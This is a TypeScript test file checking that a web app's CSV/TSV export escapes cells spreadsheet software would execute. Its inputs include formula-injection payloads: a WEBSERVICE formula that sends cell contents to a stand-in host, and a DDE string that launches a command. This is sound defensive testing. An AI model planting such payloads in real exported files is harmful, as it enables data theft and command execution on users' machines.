import assert from "node:assert/strict";
import { test } from "node:test";
import { forDownload, neutralised, risky } from "../../apps/web/src/lib/csv.ts";

test("fields Excel would run become text", () => {
  for (const [given, wanted] of [
    ['=WEBSERVICE("https://x/?"&A1),b', `"'=WEBSERVICE(""https://x/?""&A1)",b`],
    ["+cmd|' /C calc'!A0", `"'+cmd|' /C calc'!A0"`],
    ["@SUM(1)", `"'@SUM(1)"`],
    ['"=1+1",x', `"'=1+1",x`],
    ["a,-2+3", `a,"'-2+3"`],
  ] as const)
    assert.equal(neutralised(given, ","), wanted);
});

test("plain values and the file's shape stay", () => {
  assert.equal(neutralised("a,b\r\n-5,1e3\n\"x,y\",z\n", ","), "a,b\r\n-5,1e3\n\"x,y\",z\n");
  assert.equal(neutralised("", ","), "");
  assert.equal(neutralised("a\t=1", "\t"), "a\t\"'=1\"");
  assert.equal(risky("-12.5"), false);
  assert.equal(risky("-x"), true);
});

test("only CSV and TSV files change", () => {
  assert.equal(forDownload("rows.json", "=1"), "=1");
  assert.equal(forDownload("rows.CSV", "=1"), `"'=1"`);
});
